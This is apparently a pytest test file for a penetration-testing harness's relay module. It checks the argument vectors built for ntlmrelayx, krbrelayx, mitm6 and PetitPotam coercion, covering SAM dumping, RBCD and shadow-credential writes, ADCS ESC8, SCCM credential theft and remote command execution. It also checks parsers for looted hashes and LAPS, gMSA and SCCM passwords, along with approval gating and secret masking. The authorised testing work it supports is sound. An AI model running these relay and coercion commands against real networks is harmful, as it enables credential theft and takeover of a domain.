"""The relay tool module: ntlmrelayx argv per scenario, the target-URI derivation, option/scenario
validation, the AD-write classification, and the coercion trigger's secret masking. No listener is
started and no network is touched here — this pins the argument vectors and the allowlist. Loot
parsers are not in the module yet (their log formats await the live-verify fetch), so none here."""

from __future__ import annotations

import pytest

from turboharness.tools import relay
from turboharness import relay_models as rm


# -- target URI + argv per scenario ------------------------------------------------------------

def _spec(scenario, **kw):
    return relay.RelayStartSpec(relay_target="10.0.0.5", scenario=scenario,
                                listener_ip="10.0.0.99", **kw)


def test_smb_dump_is_the_bare_relay_sam_is_dumped_automatically():
    # verified against impacket 0.13.1 smbattack.py: an SMB relay exports <host>_samhashes with no
    # flag, and there is NO --dump-lsa flag in this ntlmrelayx (a fake one would make it error).
    argv = relay.build_relay_argv(_spec(relay.Scenario.smb_dump), output_base="/w/loot")
    assert argv == ["ntlmrelayx.py", "-t", "smb://10.0.0.5", "-smb2support", "-of", "/w/loot"]


def test_adcs_ces_scenario_is_gone():
    # impacket 0.13.1 ntlmrelayx has no CES/ESC11 relay; the scenario must not exist to build argv for.
    assert not hasattr(relay.Scenario, "adcs_ces")


def test_sccm_naa_parser_splits_on_first_colon_and_keeps_password_colons():
    # sccmpoliciesattack.py logs: Retrieved NAA account credentials: 'DOMAIN\user:pass:word'
    out = relay.parse_relay_outcome(
        "[*] Retrieved NAA account credentials: 'CORP\\svc_naa:p@ss:w0rd'\n")
    assert out["sccm_naa"] == [{"username": "CORP\\svc_naa", "password": "p@ss:w0rd"}]


def test_sccm_dp_parser_counts_packages_and_files_as_metadata():
    out = relay.parse_relay_outcome(
        "[*] Found 2 packages\n"
        "[*] Package P001 - downloaded file \\\\dp\\a.ps1\n"
        "[*] Package P001 - downloaded file \\\\dp\\b.xml\n")
    assert out["sccm_dp"] == {"packages": 2, "files": 2}


def test_rbcd_success_parser_matches_the_modules_misspelled_log_line():
    # impacket logs "Delegation rights modified succesfully!" (one 's'); the parser must still fire.
    out = relay.parse_relay_outcome(
        "[*] Delegation rights modified succesfully!\n"
        "[*] EVIL$ can now impersonate users on DC01$ via S4U2Proxy\n")
    assert any(ch["kind"] == "rbcd" and ch["object"] == "DC01$" for ch in out["changes"])


def test_adcs_esc8_builds_certfnsh_url_and_template():
    s = _spec(relay.Scenario.adcs_esc8, template="Machine")
    assert s.target_uri() == "http://10.0.0.5/certsrv/certfnsh.asp"
    argv = relay.build_relay_argv(s, output_base="/w")
    assert argv[-3:] == ["--adcs", "--template", "Machine"]


def test_sccm_scenarios_use_the_required_path_suffix():
    assert _spec(relay.Scenario.sccm_policies).target_uri().endswith("/ccm_system_windowsauth/request")
    dp = _spec(relay.Scenario.sccm_dp)
    assert dp.target_uri().endswith("/sms_dp_smspkg$/Datalib")       # the $ survives the SAFE_ARG guard
    assert relay.build_relay_argv(dp, output_base="/w")[-1] == "--sccm-dp"


def test_ldap_rbcd_add_computer_vs_escalate_and_shadowcred():
    add = relay.build_relay_argv(_spec(relay.Scenario.ldap_rbcd, add_computer="EVIL$"), output_base="/w")
    assert "--delegate-access" in add and add[add.index("--add-computer") + 1] == "EVIL$"
    esc = relay.build_relay_argv(_spec(relay.Scenario.ldap_rbcd, escalate_user="jdoe"), output_base="/w")
    assert esc[esc.index("--escalate-user") + 1] == "jdoe" and "--add-computer" not in esc
    sc = relay.build_relay_argv(_spec(relay.Scenario.ldap_shadowcred, shadow_target="DC01$"), output_base="/w")
    assert sc[-5:] == ["--shadow-target", "DC01$", "--export-type", "PFX", "--remove-mic"]
    # every LDAP target gets it: an SMB-coerced login's MIC is refused at a patched directory
    # (CVE-2019-1040); nothing else does, and it is the one option that can be switched off
    for scen in (relay.Scenario.ldap_rbcd, relay.Scenario.ldap_dump):
        opts = {"add_computer": "EVIL$"} if scen is relay.Scenario.ldap_rbcd else {}
        assert relay.build_relay_argv(_spec(scen, **opts), output_base="/w")[-1] == "--remove-mic"
    assert "--remove-mic" not in relay.build_relay_argv(_spec(relay.Scenario.smb_dump), output_base="/w")
    off = relay.build_relay_argv(_spec(relay.Scenario.ldap_dump, remove_mic=False), output_base="/w")
    assert "--remove-mic" not in off
    with pytest.raises(ValueError, match="remove_mic"):
        _spec(relay.Scenario.smb_dump, remove_mic=False)


def test_smb_exec_and_mssql_pass_freeform_values_as_single_args():
    ex = relay.build_relay_argv(_spec(relay.Scenario.smb_exec, command="whoami && net user"), output_base="/w")
    assert ex[ex.index("-c") + 1] == "whoami && net user"   # one argv element, no shell, spaces ok
    q = relay.build_relay_argv(_spec(relay.Scenario.mssql_query, query="SELECT @@version"), output_base="/w")
    assert q[q.index("-q") + 1] == "SELECT @@version"


# -- validation: options must match the scenario -----------------------------------------------

def test_wrong_option_for_scenario_is_rejected():
    with pytest.raises(ValueError):
        _spec(relay.Scenario.smb_dump, template="Machine")      # template is not an smb_dump option
    with pytest.raises(ValueError):
        _spec(relay.Scenario.ldap_shadowcred)                   # shadow_target required
    with pytest.raises(ValueError):
        _spec(relay.Scenario.smb_exec)                          # command required
    with pytest.raises(ValueError):
        _spec(relay.Scenario.ldap_rbcd, add_computer="A$", escalate_user="b")  # not both


def test_listener_must_be_an_ip_and_target_a_host():
    with pytest.raises(ValueError):
        relay.RelayStartSpec(relay_target="10.0.0.5", scenario=relay.Scenario.smb_dump,
                             listener_ip="not-an-ip")
    # a hostname relay target is fine (ldaps://dc.corp.example)
    assert relay.RelayStartSpec(relay_target="dc.corp.example", scenario=relay.Scenario.ldap_dump,
                                listener_ip="10.0.0.99").target_uri() == "ldaps://dc.corp.example"


def test_ad_write_classification():
    assert _spec(relay.Scenario.ldap_rbcd, add_computer="A$").is_ad_write()
    assert _spec(relay.Scenario.ldap_shadowcred, shadow_target="A$").is_ad_write()
    assert not _spec(relay.Scenario.smb_dump).is_ad_write()
    assert not _spec(relay.Scenario.adcs_esc8, template="User").is_ad_write()  # mint reads, not writes
    assert relay.AD_WRITE == frozenset({relay.Scenario.ldap_rbcd, relay.Scenario.ldap_shadowcred})


# -- the coercion trigger: exactly one secret, masked ------------------------------------------

def test_coerce_argv_points_the_victim_at_the_listener_and_masks_the_secret():
    req = relay.CoerceRequest(victim="10.0.0.5", listener_ip="10.0.0.99",
                              method=relay.CoercionMethod.petitpotam, domain="corp.example",
                              username="lowpriv", password="Trigger-Pw!")
    argv = relay.build_coerce_argv(req)
    assert argv[-3:] == ["-o", "LISTENER=10.0.0.99", "METHOD=Petitpotam"]
    assert "Trigger-Pw!" in argv and "Trigger-Pw!" not in relay.render_coerce_command(req)
    assert "********" in relay.render_coerce_command(req)


def test_coerce_requires_exactly_one_secret():
    base = dict(victim="10.0.0.5", listener_ip="10.0.0.99", domain="corp.example", username="u")
    with pytest.raises(ValueError):
        relay.CoerceRequest(**base)                                   # none
    with pytest.raises(ValueError):
        relay.CoerceRequest(**base, password="p", nt_hash="a" * 32)   # two


def test_coerce_hash_login_builds_lm_nt_pair_masked():
    req = relay.CoerceRequest(victim="10.0.0.5", listener_ip="10.0.0.99", domain="corp.example",
                              username="u", nt_hash="b" * 32)
    argv = relay.build_coerce_argv(req, mask=True)
    assert "-H" in argv and "********" in argv
    live = relay.build_coerce_argv(req)
    assert live[live.index("-H") + 1] == f"{relay._BLANK_LM}:{'b' * 32}"


# -- the session model carries the gating fields -----------------------------------------------

# -- loot / change parsers (formats from impacket attacks/ modules) ----------------------------

def test_parse_outcome_rbcd_is_metadata_only():
    out = relay.parse_relay_outcome(
        "LDAP Delegation rights modified successfully!\n"
        "LDAP EVIL$ can now impersonate users on DC01$ via S4U2Proxy\n"
    )
    assert out["computer"] is None and out["shadowcred"] is None
    assert out["changes"] == [{
        "kind": "rbcd", "object": "DC01$", "value": "EVIL$",
        "revert_hint": "clear msDS-AllowedToActOnBehalfOfOtherIdentity on DC01$ "
                       "(it now trusts EVIL$ for S4U2Proxy)",
    }]


def test_parse_outcome_add_computer_separates_password_as_secret():
    out = relay.parse_relay_outcome("Adding new computer with username: EVIL$ and password: S3cr3tGen! result: OK\n")
    assert out["computer"] == {"name": "EVIL$", "password": "S3cr3tGen!"}       # password is depot-bound
    assert out["changes"][0]["kind"] == "computer_added" and out["changes"][0]["object"] == "EVIL$"
    assert "S3cr3tGen!" not in str(out["changes"])                               # never in the metadata


def test_parse_outcome_shadowcred_pfx_path_and_password():
    out = relay.parse_relay_outcome(
        "Updated the msDS-KeyCredentialLink attribute of the target object\n"
        "Saved PFX (#PKCS12) certificate & key at path: abcd1234.pfx\n"
        "Must be used with password: aGxKpQ19Zz0ab12cd34e\n"
    )
    assert out["shadowcred"] == {"pfx_path": "abcd1234.pfx", "pfx_password": "aGxKpQ19Zz0ab12cd34e"}
    assert any(c["kind"] == "shadowcred" for c in out["changes"])
    assert "aGxKpQ19Zz0ab12cd34e" not in str(out["changes"])                    # password not in metadata


def test_parse_outcome_adcs_and_sam():
    out = relay.parse_relay_outcome("GOT CERTIFICATE! ID 42\nWriting PKCS#12 certificate to administrator.pfx\n")
    assert out["adcs"] == {"cert_id": "42", "pfx_path": "administrator.pfx"}
    dump = relay.parse_relay_outcome("[*] Done dumping SAM hashes for host: 10.0.0.5\n")
    assert dump["sam_done"] and dump["changes"] == []
    rows = relay.parse_sam_hashes(
        "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
        "WDAGUtilityAccount$:504:aad3b435b51404eeaad3b435b51404ee:" + "0" * 32 + ":::\n",
        host="10.0.0.5",
    )
    assert [r["account"] for r in rows] == ["Administrator"]                     # machine $ skipped
    assert rows[0]["nt_hash"] == "31d6cfe0d16ae931b73c59d7e0c089c0" and rows[0]["found_on"] == "10.0.0.5"


def test_relay_session_exposes_the_gated_action_fields():
    s = _spec(relay.Scenario.adcs_esc8, template="Machine")
    sess = rm.RelaySession(scenario=s.scenario, playbook=rm.playbook_id(s.scenario),
                           start_spec=s, listener_ip=s.listener_ip)
    assert sess.playbook == "relay:adcs_esc8"
    assert sess.action_class is relay.ActionClass.intrusive
    assert sess.status is rm.RelayStatus.pending_approval
    assert sess.decided_by is None and sess.open_changes() == []


def test_the_ldap_dump_files_and_the_exec_output_are_read():
    """The relayed LDAP dump writes LAPS and gMSA passwords to files and the SMB exec prints its
    command's output; all three were dropped unread before."""
    laps = relay.parse_laps_dump(
        "DN:CN=WS01,OU=Workstations,DC=corp,DC=example\nPassword:Sup3rLAPS!\n"
        "DN:CN=WS02,OU=Workstations,DC=corp,DC=example\nPassword:\n"
        "DN:CN=WS03,CN=Computers,DC=corp,DC=example\nPassword:None\n"
        "DN:CN=SQL01,OU=Servers,DC=sevenkingdoms,DC=local\nPassword:An0ther#PW\n")
    assert laps == [{"computer": "WS01", "password": "Sup3rLAPS!", "realm": "corp.example"},
                    {"computer": "SQL01", "password": "An0ther#PW", "realm": "sevenkingdoms.local"}]
    assert relay.parse_gmsa_dump("SVC_WEB$:::209c6174da490caeb422f3fa5a7b6f8c\njunk\n"
                                 "svc_sql:::AABBCCDDAABBCCDDAABBCCDDAABBCCDD\n") == [
        {"account": "SVC_WEB$", "nt_hash": "209c6174da490caeb422f3fa5a7b6f8c"},
        {"account": "svc_sql", "nt_hash": "aabbccddaabbccddaabbccddaabbccdd"}]
    out = ("[*] Servers started, waiting for connections\n"
           "[*] Authenticating connection from 10.0.0.9 as CORP/DC01$\n"
           "[*] Executed specified command on host: 10.0.0.5\n"
           " whoami\n nt authority/system\n\n"
           "[*] SMBD: Received request from 10.0.0.9\n")
    assert relay.parse_exec_output(out) == "whoami\n nt authority/system"
    assert relay.parse_exec_output("[*] nothing happened\n") == ""
    assert relay.parse_adcs_services(
        "[*] Found ADCS enrollment service `CORP-CA` on host `ca01.corp.example`, offering templates: User\n"
        "[*] Found ADCS enrollment service `CORP-CA` on host `ca01.corp.example`, offering templates: User\n"
        "[*] No templates offered by the enrollment services\n"
        "[*] Found ADCS enrollment service `ROOT-CA` on host `rootca.corp.example`, offering templates: None\n"
    ) == [{"service": "CORP-CA", "host": "ca01.corp.example"},
          {"service": "ROOT-CA", "host": "rootca.corp.example"}]


def test_the_query_output_and_the_distribution_point_files_are_collected(tmp_path):
    """An mssql_query relay prints its rows unlogged after "Executing SQL:"; a relayed SCCM DP
    attack downloads files under a loot directory. Both were dropped before."""
    out = ("[*] Authenticating connection from 10.0.0.9 as CORP/WS01$\n"
           "[*] Executing SQL: select name from sys.databases\n"
           "name\nmaster\ntempdb\n\n"
           "[*] Executing SQL: select suser_name()\n"
           "CORP\\WS01$\n"
           "[-] Something failed\n")
    assert relay.parse_query_output(out) == "name\nmaster\ntempdb\n\nCORP\\WS01$"
    assert relay.parse_query_output("[*] nothing\n") == ""
    root = tmp_path / "ws01_sccm_dp_loot" / "packages"
    (root / "PKG010001").mkdir(parents=True)
    (root / "PKG010001" / "install.ps1").write_bytes(b"$pw = 'Svc-P@ss-1'\n")
    (root / "PKG010001" / "settings.xml").write_bytes(b"<settings/>")
    (root / "PKG010001" / "cert.pfx").write_bytes(b"\x30\x82\x01\x02pfx")
    (root / "PKG010002").mkdir()
    (root / "PKG010002" / "too_big.bin").write_bytes(b"x" * (relay.FILE_CAP + 1))
    (root / "PKG010002" / "empty.txt").write_bytes(b"")
    (tmp_path / "ws01_sccm_dp_loot" / "index.txt").write_text("PKG010001\n")
    files, skipped = relay.parse_dp_loot(tmp_path)
    assert [f["path"] for f in files] == ["ws01_sccm_dp_loot/packages/PKG010001/cert.pfx",
                                          "ws01_sccm_dp_loot/packages/PKG010001/install.ps1",
                                          "ws01_sccm_dp_loot/packages/PKG010001/settings.xml"]
    assert skipped == 2 and files[1]["size"] == 19
    import base64
    assert base64.b64decode(files[1]["b64"]).startswith(b"$pw")
    assert relay.parse_dp_loot(tmp_path / "nowhere") == ([], 0)


# -- krbrelayx: unconstrained-delegation TGT capture --------------------------------------------

def _krb_spec(**kw):
    base = dict(relay_target="10.0.0.5", scenario=relay.Scenario.krbrelayx,
                listener_ip="10.0.0.99", account="DC01$")
    base.update(kw)
    return relay.RelayStartSpec(**base)


def test_krbrelayx_argv_has_no_relay_uri_and_is_bounded_by_timeout():
    spec = _krb_spec(timeout_s=120)
    req = relay.KrbRelayStartRequest(spec=spec, nt_hash="ab" * 16)
    argv = relay.build_krbrelayx_argv(req, output_base="/w/loot")
    assert argv == ["timeout", "120", "krbrelayx.py",
                    "-ip", "10.0.0.99", "-l", "/w/loot", "-f", "ccache",
                    "-dc-ip", "10.0.0.5",
                    "-hashes", "aad3b435b51404eeaad3b435b51404ee:" + "ab" * 16]
    assert "-t" not in argv
    masked = relay.build_krbrelayx_argv(req, output_base="/w/loot", mask=True)
    assert "ab" * 16 not in masked and "********" in masked


def test_krbrelayx_password_rides_with_its_salt_and_both_are_masked():
    spec = _krb_spec(salt="CORP.LOCALhostdc01.corp.local")
    req = relay.KrbRelayStartRequest(spec=spec, password="Mach-Pw-77")
    argv = relay.build_krbrelayx_argv(req, output_base="/w/loot")
    assert argv[argv.index("-p") + 1] == "Mach-Pw-77"
    assert argv[argv.index("-s") + 1] == "CORP.LOCALhostdc01.corp.local"
    shown = relay.render_krbrelayx_command(req)
    assert "Mach-Pw-77" not in shown and "CORP.LOCALhostdc01" not in shown


def test_krbrelayx_takes_aes_and_refuses_a_password_without_a_salt():
    req = relay.KrbRelayStartRequest(spec=_krb_spec(), aes_key="cd" * 32)
    argv = relay.build_krbrelayx_argv(req, output_base="/w/loot")
    assert argv[argv.index("-aesKey") + 1] == "cd" * 32
    with pytest.raises(ValueError, match="salt"):
        relay.KrbRelayStartRequest(spec=_krb_spec(), password="x")


def test_krbrelayx_spec_needs_its_account_and_dc_and_refuses_other_scenarios_options():
    with pytest.raises(ValueError, match="account"):
        _krb_spec(account=None)
    with pytest.raises(ValueError, match="domain controller"):
        _krb_spec(relay_target="")
    with pytest.raises(ValueError, match="not an option"):
        _krb_spec(command="whoami")
    with pytest.raises(ValueError, match="krbrelayx"):
        _spec(relay.Scenario.smb_dump, account="DC01$")
    with pytest.raises(ValueError, match="krbrelayx"):
        _spec(relay.Scenario.smb_dump, timeout_s=60)


def test_krbrelayx_parser_reads_the_principals_and_saved_names_and_keeps_no_bytes():
    stdout = (
        "[*] Got ticket for DC01$@CORP.LOCAL [krbtgt/CORP.LOCAL]\n"
        "[*] Saving ticket in DC01$@CORP.LOCAL_krbtgt@CORP.LOCAL.ccache\n"
        "[-] Ciphertext integrity failed. Most likely the account password or AES key is incorrect\n")
    parsed = relay.parse_krbrelayx(stdout)
    assert parsed["tickets"] == [{"account": "DC01$", "realm": "CORP.LOCAL",
                                  "service": "krbtgt/CORP.LOCAL"}]
    assert parsed["saved"] == ["DC01$@CORP.LOCAL_krbtgt@CORP.LOCAL.ccache"]
    assert "Ciphertext integrity failed" in parsed["error"]
    assert relay.ticket_name_parts("DC01$@CORP.LOCAL_krbtgt@CORP.LOCAL.ccache") == ("DC01$", "CORP.LOCAL")


# -- mitm6: DHCPv6/WPAD poisoning that feeds the relay -----------------------------------------

def _mitm6(**kw):
    base = dict(scenario=relay.Scenario.mitm6, listener_ip="10.0.0.99",
                targets=["10.0.0.0/24"], mitm6_domains=["corp.example"], timeout_s=120)
    base.update(kw)
    return relay.RelayStartSpec(**base)


def test_mitm6_argv_answers_only_the_named_domains_on_the_gated_interface():
    argv = relay.build_mitm6_argv(_mitm6(relay_target="10.0.0.5"), interface="eth1")
    assert argv == ["timeout", "120", "mitm6", "-i", "eth1", "-v", "-4", "10.0.0.99",
                    "-d", "corp.example", "-l", "corp.example", "-r", "10.0.0.5"]
    assert relay.build_mitm6_argv(_mitm6(relay_target=""), interface="eth1")[-2:-1] == ["-l"]
    assert "mitm6" in relay.render_mitm6_command(_mitm6(), interface="eth1")


def test_mitm6_is_a_poisoner_with_no_relay_uri():
    spec = _mitm6()
    with pytest.raises(ValueError, match="no relay target URI"):
        spec.target_uri()
    with pytest.raises(ValueError, match="own builders"):
        relay.build_relay_argv(spec, output_base="/w/loot")
    assert spec.action_class() == relay.ACTION_CLASS


def test_mitm6_refuses_wildcards_unscoped_or_empty_domains_and_other_options():
    for over in ({"mitm6_domains": []}, {"mitm6_domains": ["*"]}, {"mitm6_domains": ["corp"]},
                 {"mitm6_domains": ["10.0.0.1"]}, {"mitm6_domains": ["corp.example", "CORP.EXAMPLE"]},
                 {"mitm6_domains": [f"d{n}.example" for n in range(9)]},
                 {"targets": []}, {"names": ["WPAD"]}, {"wpad": True},
                 {"pivot_id": "pivot-1"}, {"command": "whoami"}):
        with pytest.raises(ValueError):
            _mitm6(**over)
    with pytest.raises(ValueError, match="option of scenario mitm6"):
        relay.RelayStartSpec(relay_target="10.0.0.5", scenario=relay.Scenario.smb_dump,
                             listener_ip="10.0.0.99", mitm6_domains=["corp.example"])
    with pytest.raises(ValueError, match="krbrelayx or mitm6"):
        relay.RelayStartSpec(relay_target="10.0.0.5", scenario=relay.Scenario.smb_dump,
                             listener_ip="10.0.0.99", timeout_s=60)
